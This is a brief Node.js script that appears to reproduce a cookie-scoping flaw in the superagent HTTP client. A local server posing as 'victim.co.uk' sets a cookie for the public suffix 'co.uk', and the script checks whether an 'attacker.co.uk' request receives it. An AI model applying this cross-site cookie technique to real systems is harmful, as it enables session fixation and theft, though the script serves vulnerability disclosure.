import http from "node:http";
import { createRequire } from "node:module";

const require = createRequire(new URL("../lib-repro/package.json", import.meta.url));
const request = require("superagent");
const lookup = (hostname, options, callback) => {
  if (typeof options === "function") {
    callback = options;
    options = {};
  }
  if (options && options.all) return callback(null, [{ address: "127.0.0.1", family: 4 }]);
  callback(null, "127.0.0.1", 4);
};

const received = [];
const server = http.createServer((req, res) => {
  const host = req.headers.host.split(":")[0];
  if (host === "victim.co.uk") {
    res.setHeader("Set-Cookie", "session=planted; Path=/; Domain=co.uk");
    res.end("set");
  } else {
    received.push({ host, cookie: req.headers.cookie || "" });
    res.end("ok");
  }
});

await new Promise((resolve) => server.listen(0, "127.0.0.1", resolve));
const port = server.address().port;
const agent = request.agent();
await agent.get(`http://victim.co.uk:${port}/`).lookup(lookup);
await agent.get(`http://attacker.co.uk:${port}/victim`).lookup(lookup);
console.log("received", JSON.stringify(received));
server.close();
